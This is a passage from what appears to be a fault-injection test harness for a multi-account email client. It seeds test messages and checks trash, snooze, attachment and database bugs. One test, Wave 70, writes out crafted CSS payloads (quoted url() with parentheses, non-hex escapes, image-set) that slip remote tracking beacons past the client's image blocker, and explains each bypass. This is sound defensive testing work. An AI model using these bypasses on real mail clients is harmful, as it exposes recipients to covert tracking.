    if (seenProviders.has(m.providerKind)) return false;
    seenProviders.add(m.providerKind);
    return true;
  });

  const activeMb = targets.find((m) => m.providerKind === "gmail") ?? targets[0];
  if (!activeMb) return;
  const ts = Date.now();

  const seeded: Array<{ mb: (typeof targets)[number]; subject: string }> = [];

  // Step 1: Inject 1 fresh INBOX email per primary account across all 5 providers
  for (const mb of targets) {
    const subject = `W67-UNIFIED-UNDO-TRASH-${mb.providerKind.toUpperCase()}-${ts}`;
    const raw = buildMimeMessage({
      from: `Important Sender <w67-sender-${mb.providerKind}@chaos.test>`,
      to: [mb.email],
      subject,
      date: new Date(ts - 5_000),
      messageId: `<w67-undo-trash-${mb.providerKind}-${ts}@chaos.test>`,
      textBody: `Wave 67 unified undo trash test for ${mb.accountId}.`,
      htmlBody: `<p>Wave 67 unified undo trash test for <strong>${mb.accountId}</strong>.</p>`,
    });

    await safeAttack("wave67-inject", mb.accountId, `${mb.providerKind}-inject`, async () => {
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
    });

    seeded.push({ mb, subject });
  }

  // Step 2: Sync so all 5 injected messages land in SQLite INBOX
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));

  // Step 3: For each of the 5 providers, open the thread in Unified Mailbox ("All Accounts")
  //         while activeAccountId is pinned to activeMb (Gmail), click ActionBar "Delete",
  //         verify the "Moved to Trash" toast shows "Undo", click "Undo", and verify reload.
  for (const item of seeded) {
    let uiOk = false;
    let threadId: string | null = null;
    let toastSeen = false;
    let toastText = "";
    let undoBtnVisible = false;
    let undoClicked = false;
    let reappearedInUnifiedInboxList = false;
    let immediateSqliteLabels: string[] = [];
    let uiError: string | undefined;

    await safeAttack("wave67-unified-undo-trash", item.mb.accountId, `${item.mb.providerKind}-trash-undo`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        threadId: string | null;
        toastSeen: boolean;
        toastText: string;
        undoBtnVisible: boolean;
        undoClicked: boolean;
        reappearedInUnifiedInboxList: boolean;
        immediateSqliteLabels: string[];
        error?: string;
      }>(ep.adminUrl, "/fault/ui-unified-undo-trash", {
        activeEmail: activeMb.email,
        targetAccountId: item.mb.accountId,
        targetEmail: item.mb.email,
        subject: item.subject,
      });
      uiOk = res.ok;
      threadId = res.threadId ?? null;
      toastSeen = res.toastSeen;
      toastText = res.toastText ?? "";
      undoBtnVisible = res.undoBtnVisible;
      undoClicked = res.undoClicked;
      reappearedInUnifiedInboxList = res.reappearedInUnifiedInboxList;
      immediateSqliteLabels = res.immediateSqliteLabels ?? [];
      uiError = res.error;
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-unified-undo-trash", {
      activeAccountId: activeMb.accountId,
      activeProviderKind: activeMb.providerKind,
      activeEmail: activeMb.email,
      targetAccountId: item.mb.accountId,
      targetProviderKind: item.mb.providerKind,
      targetEmail: item.mb.email,
      subject: item.subject,
      threadId,
      uiOk,
      uiError,
      toastSeen,
      toastText,
      undoBtnVisible,
      undoClicked,
      reappearedInUnifiedInboxList,
      immediateSqliteLabels,
    });
  }

  // Step 4: Trigger reconciliation sync and restore default active account
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3000));
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 68: Live UI Unified Mailbox ("All Accounts") Trashed Thread Leakage
 * in Unread / All Mail / Starred / Search Views Across All 5 Providers.
 *
 * Targets `src/services/db/unifiedMail.ts:39-46` (`getUnifiedThreads`):
 *   `getUnifiedThreads` explicitly excludes `SPAM` threads via `NOT EXISTS (... label_id = 'SPAM')`,
 *   but omits excluding `TRASH` threads. As a result, when a user trashes an email from
 *   Unified Mailbox ("All Accounts") -> "Unread" (default tab), the trashed thread:
 *     1. Remains visible in "Unread" (retained via `sessionUnread` / unread status because TRASH is not excluded),
 *     2. Leaks into "All mail",
 *     3. Leaks into "Starred" (when starred),
 *     4. Leaks into "Search all accounts" results.
 */
async function runWave68UiUnifiedTrashLeak(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const seenProviders = new Set<string>();
  const targets = manifest.mailboxes.filter((m) => {
    if (seenProviders.has(m.providerKind)) return false;
    seenProviders.add(m.providerKind);
    return true;
  });

  const ts = Date.now();
  const seeded: Array<{ mb: (typeof targets)[number]; subject: string }> = [];

  // Step 1: Inject 1 fresh unread INBOX email per primary account across all 5 providers
  for (const mb of targets) {
    const subject = `W68-UNIFIED-TRASH-LEAK-${mb.providerKind.toUpperCase()}-${ts}`;
    const raw = buildMimeMessage({
      from: `Trash Leak Sender <w68-sender-${mb.providerKind}@chaos.test>`,
      to: [mb.email],
      subject,
      date: new Date(ts - 5_000),
      messageId: `<w68-trash-leak-${mb.providerKind}-${ts}@chaos.test>`,
      textBody: `Wave 68 unified trash leak test for ${mb.accountId}.`,
      htmlBody: `<p>Wave 68 unified trash leak test for <strong>${mb.accountId}</strong>.</p>`,
    });

    await safeAttack("wave68-inject", mb.accountId, `${mb.providerKind}-inject`, async () => {
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
    });

    seeded.push({ mb, subject });
  }

  // Step 2: Sync so all 5 injected messages land in SQLite INBOX as unread
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));

  // Step 3: For each provider, open the unread thread in UnifiedMailbox ("All Accounts" -> "Unread"),
  //         star it, click ActionBar "Delete" (Trash), and verify it does NOT leak into
  //         Unread, All mail, Starred, or Search all accounts.
  for (const item of seeded) {
    let uiOk = false;
    let threadId: string | null = null;
    let visibleInUnreadBeforeTrash = false;
    let visibleInUnreadAfterTrash = false;
    let visibleInAllMailAfterTrash = false;
    let visibleInStarredAfterTrash = false;
    let visibleInSearchAfterTrash = false;
    let sqliteLabelsAfterTrash: string[] = [];
    let uiError: string | undefined;

    await safeAttack("wave68-unified-trash-leak", item.mb.accountId, `${item.mb.providerKind}-trash-leak`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        threadId: string | null;
        visibleInUnreadBeforeTrash: boolean;
        visibleInUnreadAfterTrash: boolean;
        visibleInAllMailAfterTrash: boolean;
        visibleInStarredAfterTrash: boolean;
        visibleInSearchAfterTrash: boolean;
        sqliteLabelsAfterTrash: string[];
        error?: string;
      }>(ep.adminUrl, "/fault/ui-unified-trash-leak", {
        targetAccountId: item.mb.accountId,
        targetEmail: item.mb.email,
        subject: item.subject,
      });
      uiOk = res.ok;
      threadId = res.threadId ?? null;
      visibleInUnreadBeforeTrash = res.visibleInUnreadBeforeTrash;
      visibleInUnreadAfterTrash = res.visibleInUnreadAfterTrash;
      visibleInAllMailAfterTrash = res.visibleInAllMailAfterTrash;
      visibleInStarredAfterTrash = res.visibleInStarredAfterTrash;
      visibleInSearchAfterTrash = res.visibleInSearchAfterTrash;
      sqliteLabelsAfterTrash = res.sqliteLabelsAfterTrash ?? [];
      uiError = res.error;
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-unified-trash-leak", {
      targetAccountId: item.mb.accountId,
      targetProviderKind: item.mb.providerKind,
      targetEmail: item.mb.email,
      subject: item.subject,
      threadId,
      uiOk,
      uiError,
      visibleInUnreadBeforeTrash,
      visibleInUnreadAfterTrash,
      visibleInAllMailAfterTrash,
      visibleInStarredAfterTrash,
      visibleInSearchAfterTrash,
      sqliteLabelsAfterTrash,
    });
  }

  // Step 4: Trigger reconciliation sync and restore default active account
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3000));
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 69: Live UI Unified Mailbox ("All Accounts") Snooze & Pin State/View Bugs
 * Across All 5 Providers.
 *
 * Targets three bugs in Unified Mailbox ("All Accounts"):
 *   1. `ActionBar.tsx:276-298` + `src/services/db/threads.ts:428-449`: Pinning a
 *      thread updates SQLite (`is_pinned = 1`) and `useThreadStore`, but never
 *      dispatches `"suitemail-thread-changed"`, so `UnifiedMailbox` keeps a stale
 *      `selected` object and the ActionBar button stays stuck as "Pin (p)" instead
 *      of flipping to "Unpin (p)".
 *   2. `ActionBar.tsx:191`: `handleSnooze` calls `removeThreadAndAdvance(thread.id)`
 *      without `activeAccountId`, so in UnifiedMailbox (`selectedId = JSON.stringify([accountId, threadId])`)
 *      `wasViewed` is `false` and the snoozed thread stays stuck open in the reading pane.
 *   3. `src/services/db/unifiedMail.ts:39-44`: `getUnifiedThreads` excludes `SPAM`
 *      and `TRASH` but omits excluding `SNOOZED` / `is_snoozed = 1`, so a snoozed
 *      unread thread leaks into UnifiedMailbox "Unread".
 */
async function runWave69UiUnifiedSnoozePin(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const seenProviders = new Set<string>();
  const targets = manifest.mailboxes.filter((m) => {
    if (seenProviders.has(m.providerKind)) return false;
    seenProviders.add(m.providerKind);
    return true;
  });

  const ts = Date.now();
  const seeded: Array<{ mb: (typeof targets)[number]; subject: string }> = [];

  // Step 1: Inject 1 fresh unread INBOX email per primary account across all 5 providers
  for (const mb of targets) {
    const subject = `W69-UNIFIED-SNOOZE-PIN-${mb.providerKind.toUpperCase()}-${ts}`;
    const raw = buildMimeMessage({
      from: `Snooze Pin Sender <w69-sender-${mb.providerKind}@chaos.test>`,
      to: [mb.email],
      subject,
      date: new Date(ts - 5_000),
      messageId: `<w69-snooze-pin-${mb.providerKind}-${ts}@chaos.test>`,
      textBody: `Wave 69 unified snooze & pin test for ${mb.accountId}.`,
      htmlBody: `<p>Wave 69 unified snooze &amp; pin test for <strong>${mb.accountId}</strong>.</p>`,
    });

    await safeAttack("wave69-inject", mb.accountId, `${mb.providerKind}-inject`, async () => {
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
    });

    seeded.push({ mb, subject });
  }

  // Step 2: Sync so all 5 injected messages land in SQLite INBOX
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));

  // Step 3: For each provider, open the thread in UnifiedMailbox ("All Accounts" -> "Inbox"),
  //         click Pin (p), mark unread, click Snooze (h) -> Tomorrow morning, and verify
  //         Pin toggle update, reading pane closure, Inbox removal, and Unread isolation.
  for (const item of seeded) {
    let uiOk = false;
    let threadId: string | null = null;
    let sqlitePinnedAfterClick = false;
    let pinButtonFlippedToUnpin = false;
    let sqliteSnoozedAfterClick = false;
    let sqliteLabelsAfterSnooze: string[] = [];
    let readingPaneStillShowsSnoozedThread = false;
    let visibleInInboxAfterSnooze = false;
    let visibleInUnreadAfterSnooze = false;
    let uiError: string | undefined;

    await safeAttack("wave69-unified-snooze-pin", item.mb.accountId, `${item.mb.providerKind}-snooze-pin`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        threadId: string | null;
        sqlitePinnedAfterClick: boolean;
        pinButtonFlippedToUnpin: boolean;
        sqliteSnoozedAfterClick: boolean;
        sqliteLabelsAfterSnooze: string[];
        readingPaneStillShowsSnoozedThread: boolean;
        visibleInInboxAfterSnooze: boolean;
        visibleInUnreadAfterSnooze: boolean;
        error?: string;
      }>(ep.adminUrl, "/fault/ui-unified-snooze-pin", {
        targetAccountId: item.mb.accountId,
        targetEmail: item.mb.email,
        subject: item.subject,
      });
      uiOk = res.ok;
      threadId = res.threadId ?? null;
      sqlitePinnedAfterClick = res.sqlitePinnedAfterClick;
      pinButtonFlippedToUnpin = res.pinButtonFlippedToUnpin;
      sqliteSnoozedAfterClick = res.sqliteSnoozedAfterClick;
      sqliteLabelsAfterSnooze = res.sqliteLabelsAfterSnooze ?? [];
      readingPaneStillShowsSnoozedThread = res.readingPaneStillShowsSnoozedThread;
      visibleInInboxAfterSnooze = res.visibleInInboxAfterSnooze;
      visibleInUnreadAfterSnooze = res.visibleInUnreadAfterSnooze;
      uiError = res.error;
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-unified-snooze-pin", {
      targetAccountId: item.mb.accountId,
      targetProviderKind: item.mb.providerKind,
      targetEmail: item.mb.email,
      subject: item.subject,
      threadId,
      uiOk,
      uiError,
      sqlitePinnedAfterClick,
      pinButtonFlippedToUnpin,
      sqliteSnoozedAfterClick,
      sqliteLabelsAfterSnooze,
      readingPaneStillShowsSnoozedThread,
      visibleInInboxAfterSnooze,
      visibleInUnreadAfterSnooze,
    });
  }

  // Step 4: Trigger reconciliation sync and restore default active account
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3000));
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 70: Live UI Composer Quoted Preview CSS Quoted-Parenthesis `url("...)")`,
 * Non-Hex CSS Backslash Escape `\u\r\l(...)`, and Quoted-Parenthesis `image-set("...)" 1x)`
 * Remote Beacon Bypass Across All 5 Providers.
 *
 * Targets `src/utils/imageBlocker.ts:36-65` + `src/components/composer/Composer.tsx:1196-1201`:
 *   1. `stripCssRemoteUrls()` line 49 (`/url\(\s*(["']?)\s*(?:https?:)?\/\/[^)"']*\1\s*\)/gi`)
 *      and fallback line 119 (`/url\(\s*(["']?)(https?:\/\/[^)"']*)\1\s*\)/gi`) exclude `)`
 *      via `[^)"']*`, so any valid CSS quoted `url('http://.../beacon?p=(1)')` containing a
 *      closing parenthesis completely bypasses stripping.
 *   2. `decodeCssEscapes()` lines 36-42 only decodes hex escapes (`\\[0-9a-fA-F]{1,6}\s?`),
 *      leaving non-hex CSS Syntax Level 3 character escapes like `\u\r\l('http://...')`
 *      intact; Chromium decodes `\u\r\l(...)` to `url(...)` and fetches the remote beacon.
 *   3. `stripCssRemoteUrls()` line 51 (`/((?:-webkit-)?image-set\()([^)]*)(\))/gi`) uses
 *      `([^)]*)`, which stops at the `)` inside a quoted `image-set('http://...?p=(1)' 1x)` URL.
 */
async function runWave70UiQuotedCssParenEscBeaconBypass(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  console.log("[chaos-attacker] === Wave 70: Live UI Composer Quoted CSS Quoted-Paren & Non-Hex Escape Beacon Bypass ===");

  const providerKinds: Array<MailboxSpec["providerKind"]> = ["gmail", "imap", "proton", "ews", "msgraph"];
  const targets = providerKinds
    .map((kind) => manifest.mailboxes.find((m) => m.providerKind === kind))
    .filter((m): m is MailboxSpec => Boolean(m));

  const tag = Date.now().toString(36);
  const now = Date.now();

  const plans = targets.map((mb) => {
    const subject = `Wave70CssParenEscBeacon-${mb.accountId}-${tag}`;
    const parenUrl = `${ep.adminUrl}/css-paren-esc-beacon/wave70-paren-url-${mb.accountId}-${tag}.png?p=(1)`;
    const nonHexEscUrl = `${ep.adminUrl}/css-paren-esc-beacon/wave70-nonhex-esc-${mb.accountId}-${tag}.png`;
    const imgsetParenUrl = `${ep.adminUrl}/css-paren-esc-beacon/wave70-imgset-paren-${mb.accountId}-${tag}.png?p=(1)`;
    return { mb, subject, parenUrl, nonHexEscUrl, imgsetParenUrl };
  });

  // Phase 1: Deliver crafted HTML emails to INBOX across all 5 providers
  for (const plan of plans) {
    const { mb, subject, parenUrl, nonHexEscUrl, imgsetParenUrl } = plan;
    await safeAttack("wave70-ui-quoted-css-paren-esc", mb.accountId, `${mb.providerKind}-deliver-css-paren-esc-beacon`, async () => {
      const raw = buildMimeMessage({
        from: `CSS Escape Tracker <w70-tracker@wave70.test>`,
        to: [mb.email],
        subject,
        date: new Date(now - 5_000),
        messageId: `<wave70-${mb.accountId}-${tag}@wave70.test>`,
        textBody: `Wave 70 quoted CSS paren & non-hex escape beacon test for ${mb.accountId}.`,
        htmlBody: [
          `<html><body>`,
          `<p>Wave 70 quoted CSS paren &amp; non-hex escape beacon test for ${mb.accountId}.</p>`,
          `<div style="background-image: url('${parenUrl}'); width: 24px; height: 24px;">w70-paren-url</div>`,
          `<div style="background-image: \\u\\r\\l('${nonHexEscUrl}'); width: 24px; height: 24px;">w70-nonhex-esc</div>`,
          `<div style="background-image: image-set('${imgsetParenUrl}' 1x); width: 24px; height: 24px;">w70-imgset-paren</div>`,
          `</body></html>`,
        ].join(""),
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      return `subject=${subject}`;
    });
  }

  // Sync so SuiteMail ingests all 5 messages into SQLite INBOX
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 6000));
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));

  // Phase 2: Right-click Reply -> click "Show quoted text" in Composer and inspect DOM + live HTTP beacons
  for (const plan of plans) {
    const { mb, subject } = plan;
    await safeAttack("wave70-ui-quoted-css-paren-esc", mb.accountId, `${mb.providerKind}-ui-reply-expand-quote-css-paren-esc`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        error?: string;
        observation?: {
          quoteExpanded: boolean;
          leakedInlineStyles: string[];
          leakedComputedBgUrls: string[];
        };
      }>(ep.adminUrl, "/fault/ui-reply-expand-quote-css-paren-esc", {
        accountId: mb.accountId,
        providerKind: mb.providerKind,
        email: mb.email,
        subject,
      });
      const obs = res.observation;
      return `ok=${res.ok} expanded=${obs?.quoteExpanded ?? false} leakedInline=${obs?.leakedInlineStyles.length ?? 0} leakedBg=${obs?.leakedComputedBgUrls.length ?? 0}${res.error ? ` err=${res.error}` : ""}`;
    });
  }

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 71: Live UI Attachment Library Spam & Trash Leakage across all 5 providers.
 *
 * Targets:
 * - `src/services/db/attachments.ts:69-86` (`getAttachmentsForAccount`)
 * - `src/services/db/attachments.ts:98-112` (`getAttachmentSenders`)
 * - `src/services/attachments/attachmentIndex.ts:36-47, 155-160` (`indexAttachments`, `searchAttachmentText`)
 * - `src/components/attachments/AttachmentLibrary.tsx:111-127, 330-342, 405-428`
 *
 * For each of the 5 providers (Gmail, IMAP, Proton, EWS, MS Graph):
 * 1. Injects 3 INBOX emails, each with a distinct text attachment:
 *    - Legit control email (`w71-legit-<acc>.txt`)
 *    - Confidential email (`w71-secret-trash-<acc>.txt`) -> Trashed via UI ActionBar
 *    - Phishing email (`w71-phish-spam-<acc>.txt`) -> Reported as Spam via UI ActionBar
 * 2. Navigates to the Attachments Library view and checks whether Trashed or Spam
 *    attachments/senders leak into the grid/list, Sender dropdown, or Search results.
 */
async function runWave71UiAttachmentLibrarySpamTrashLeak(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const tag = String(Date.now()).slice(-6);
  const targetIds = ["gmail-1", "imap-1", "proton-1", "ews-1", "graph-1"];
  const now = Date.now();

  const plans: Array<{
    mb: MailboxSpec;
    legitSubject: string;
    trashedSubject: string;
    spamSubject: string;
    legitFilename: string;
    trashedFilename: string;
    spamFilename: string;
    trashedSenderEmail: string;
    spamSenderEmail: string;
  }> = [];

  for (const accId of targetIds) {
    const mb = manifest.mailboxes.find((m) => m.accountId === accId);
    if (!mb) continue;
    const legitSubject = `W71 Legit Control ${mb.accountId} ${tag}`;
    const trashedSubject = `W71 Confidential Trash ${mb.accountId} ${tag}`;
    const spamSubject = `W71 Phishing Spam ${mb.accountId} ${tag}`;
    const legitFilename = `w71-legit-${mb.accountId}-${tag}.txt`;
    const trashedFilename = `w71-secret-trash-${mb.accountId}-${tag}.txt`;
    const spamFilename = `w71-phish-spam-${mb.accountId}-${tag}.txt`;
    const trashedSenderEmail = `w71-trashed-${mb.accountId}@wave71.test`;
    const spamSenderEmail = `w71-spammer-${mb.accountId}@wave71.test`;

    plans.push({
      mb,
      legitSubject,
      trashedSubject,
      spamSubject,
      legitFilename,
      trashedFilename,
      spamFilename,
      trashedSenderEmail,
      spamSenderEmail,
    });

    await safeAttack("wave71-inject", mb.accountId, `${mb.providerKind}-inject-attachments`, async () => {
      const legitRaw = buildMimeMessage({
        from: `W71 Legit <w71-legit-${mb.accountId}@wave71.test>`,
        to: [mb.email],
        subject: legitSubject,
        date: new Date(now - 30_000),
        messageId: `<wave71-legit-${mb.accountId}-${tag}@wave71.test>`,
        textBody: `Legitimate control message with attachment for ${mb.accountId}.`,
        attachments: [
          {
            filename: legitFilename,
            contentType: "text/plain",
            content: `Legitimate quarterly report for ${mb.accountId} (${tag}).`,
          },
        ],
      });
      const trashedRaw = buildMimeMessage({
        from: `W71 Trashed Sender <${trashedSenderEmail}>`,
        to: [mb.email],
        subject: trashedSubject,
        date: new Date(now - 20_000),
        messageId: `<wave71-trash-${mb.accountId}-${tag}@wave71.test>`,
        textBody: `Confidential payroll file that user will trash for ${mb.accountId}.`,
        attachments: [
          {
            filename: trashedFilename,
            contentType: "text/plain",
            content: `CONFIDENTIAL PAYROLL DATA FOR ${mb.accountId} (${tag}).`,
          },
        ],
      });
      const spamRaw = buildMimeMessage({
        from: `W71 Spammer <${spamSenderEmail}>`,
        to: [mb.email],
        subject: spamSubject,
        date: new Date(now - 10_000),
        messageId: `<wave71-spam-${mb.accountId}-${tag}@wave71.test>`,
        textBody: `Urgent invoice phishing bait that user will mark as spam for ${mb.accountId}.`,
        attachments: [
          {
            filename: spamFilename,
            contentType: "text/plain",
            content: `PHISHING PAYLOAD BAIT FOR ${mb.accountId} (${tag}).`,
          },
        ],
      });

      for (const raw of [legitRaw, trashedRaw, spamRaw]) {
        await adminFault(ep.adminUrl, "/fault/inject-raw", {
          providerKind: mb.providerKind,
          email: mb.email,
          mailbox: "INBOX",
          rawBase64: raw.toString("base64"),
        });
      }
      return `injected 3 attachment msgs (tag=${tag})`;
    });
  }

  // Sync so SuiteMail ingests all 15 messages & attachments into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 6000));
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));

  for (const plan of plans) {
    await safeAttack("wave71-attachment-library-leak", plan.mb.accountId, `${plan.mb.providerKind}-attachment-library-check`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        legitAttachmentVisible: boolean;
        trashedAttachmentVisible: boolean;
        spamAttachmentVisible: boolean;
        trashedSenderInDropdown: boolean;
        spamSenderInDropdown: boolean;
        trashedAttachmentVisibleInSearch: boolean;
        spamAttachmentVisibleInSearch: boolean;
        sqliteTrashedLabels: string[];
        sqliteSpamLabels: string[];
        error?: string;
      }>(ep.adminUrl, "/fault/ui-attachment-library-spam-trash-leak", {
        targetAccountId: plan.mb.accountId,
        targetEmail: plan.mb.email,
        legitSubject: plan.legitSubject,
        trashedSubject: plan.trashedSubject,
        spamSubject: plan.spamSubject,
        legitFilename: plan.legitFilename,
        trashedFilename: plan.trashedFilename,
        spamFilename: plan.spamFilename,
        trashedSenderEmail: plan.trashedSenderEmail,
        spamSenderEmail: plan.spamSenderEmail,
      });

      await adminFault(ep.adminUrl, "/fault/record-ui-attachment-library-spam-trash-leak", {
        targetAccountId: plan.mb.accountId,
        targetProviderKind: plan.mb.providerKind,
        targetEmail: plan.mb.email,
        legitFilename: plan.legitFilename,
        trashedFilename: plan.trashedFilename,
        spamFilename: plan.spamFilename,
        trashedSenderEmail: plan.trashedSenderEmail,
        spamSenderEmail: plan.spamSenderEmail,
        uiOk: res.ok,
        uiError: res.error,
        legitAttachmentVisible: res.legitAttachmentVisible,
        trashedAttachmentVisible: res.trashedAttachmentVisible,
        spamAttachmentVisible: res.spamAttachmentVisible,
        trashedSenderInDropdown: res.trashedSenderInDropdown,
        spamSenderInDropdown: res.spamSenderInDropdown,
        trashedAttachmentVisibleInSearch: res.trashedAttachmentVisibleInSearch,
        spamAttachmentVisibleInSearch: res.spamAttachmentVisibleInSearch,
        sqliteTrashedLabels: res.sqliteTrashedLabels,
        sqliteSpamLabels: res.sqliteSpamLabels,
      });

      return `ok=${res.ok} legit=${res.legitAttachmentVisible} trashedVis=${res.trashedAttachmentVisible} spamVis=${res.spamAttachmentVisible} trashedSender=${res.trashedSenderInDropdown} spamSender=${res.spamSenderInDropdown} trashedSearch=${res.trashedAttachmentVisibleInSearch} spamSearch=${res.spamAttachmentVisibleInSearch}${res.error ? ` err=${res.error}` : ""}`;
    });
  }

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 72: Live UI EWS & MS Graph Attachment-Bearing Message Move/Rekey FK Failure.
 *
 * Targets:
 * - `src/services/db/messages.ts:170-199` (`relinkMessageId`)
 * - `src/services/email/msgraphProvider.ts:65-77` (`MsGraphProvider.moveAll`)
 * - `src/services/email/ewsProvider.ts:61-73` (`EwsProvider.moveAll`)
 * - `crates/supermail-core/src/db.rs:24` (`PRAGMA foreign_keys = ON`)
 * - `src/services/db/migrations.ts:99-111` (`attachments` FK without `ON UPDATE CASCADE`)
 *
 * On EWS and MS Graph, moving a message between folders allocates a NEW server message ID.
 * `moveAll()` calls `relinkMessageId(accountId, oldId, newId, folderId)`, which executes
 * `UPDATE attachments SET message_id = newId ...` BEFORE updating `messages.id = newId`,
 * outside a transaction and without `PRAGMA defer_foreign_keys = ON`. Because SQLite enforces
 * `PRAGMA foreign_keys = ON`, moving ANY EWS or MS Graph message that has an attachment throws
 * `FOREIGN KEY constraint failed` AFTER the server has already moved the message!
 */
async function runWave72UiAttachmentMoveRekey(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const tag = `${Date.now().toString(36)}`;
  const now = Date.now();

  const targetMailboxes = (["msgraph", "ews"] as const)
    .map((kind) => manifest.mailboxes.find((m) => m.providerKind === kind))
    .filter((m): m is MailboxSpec => Boolean(m));

  const plans: Array<{ mb: MailboxSpec; subject: string; filename: string }> = [];

  for (const mb of targetMailboxes) {
    const subject = `W72 Attachment Move Rekey ${mb.accountId} ${tag}`;
    const filename = `w72-contract-${mb.accountId}-${tag}.txt`;
    plans.push({ mb, subject, filename });

    await safeAttack("wave72-inject", mb.accountId, `${mb.providerKind}-inject-attachment-msg`, async () => {
      const raw = buildMimeMessage({
        from: `W72 Legal <w72-legal-${mb.accountId}@wave72.test>`,
        to: [mb.email],
        subject,
        date: new Date(now - 10_000),
        messageId: `<wave72-${mb.accountId}-${tag}@wave72.test>`,
        textBody: `Please archive this signed contract for ${mb.accountId} (${tag}).`,
        attachments: [
          {
            filename,
            contentType: "text/plain",
            content: `SIGNED CONTRACT PAYLOAD FOR ${mb.accountId} (${tag}).`,
          },
        ],
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      return `injected attachment msg "${subject}" (${filename})`;
    });
  }

  // Trigger sync so both messages + attachment rows are ingested into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 5000));
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3000));

  for (const plan of plans) {
    await safeAttack("wave72-move-rekey", plan.mb.accountId, `${plan.mb.providerKind}-archive-attachment-msg`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        oldMessageId: string;
        newMessageIdAfterMove: string;
        oldFolderId: string;
        newFolderIdAfterMove: string;
        attachmentCountAfterMove: number;
        attachmentMessageIdAfterMove: string;
        fkConsoleErrors: string[];
        actionFailedConsoleErrors: string[];
        starAfterMoveConsoleErrors: string[];
        sqliteIsStarredAfterFollowUp: boolean;
        sqliteMessageCountAfterSync: number;
        attachmentCountAfterSync: number;
        error?: string;
      }>(ep.adminUrl, "/fault/ui-attachment-move-rekey", {
        targetAccountId: plan.mb.accountId,
        targetEmail: plan.mb.email,
        subject: plan.subject,
        filename: plan.filename,
      });

      await adminFault(ep.adminUrl, "/fault/record-ui-attachment-move-rekey", {
        targetAccountId: plan.mb.accountId,
        targetProviderKind: plan.mb.providerKind,
        targetEmail: plan.mb.email,
        subject: plan.subject,
        filename: plan.filename,
        uiOk: res.ok,
        uiError: res.error,
        oldMessageId: res.oldMessageId,
        newMessageIdAfterMove: res.newMessageIdAfterMove,
        oldFolderId: res.oldFolderId,
        newFolderIdAfterMove: res.newFolderIdAfterMove,
        attachmentCountAfterMove: res.attachmentCountAfterMove,
        attachmentMessageIdAfterMove: res.attachmentMessageIdAfterMove,
        fkConsoleErrors: res.fkConsoleErrors,
        actionFailedConsoleErrors: res.actionFailedConsoleErrors,
        starAfterMoveConsoleErrors: res.starAfterMoveConsoleErrors,
        sqliteIsStarredAfterFollowUp: res.sqliteIsStarredAfterFollowUp,
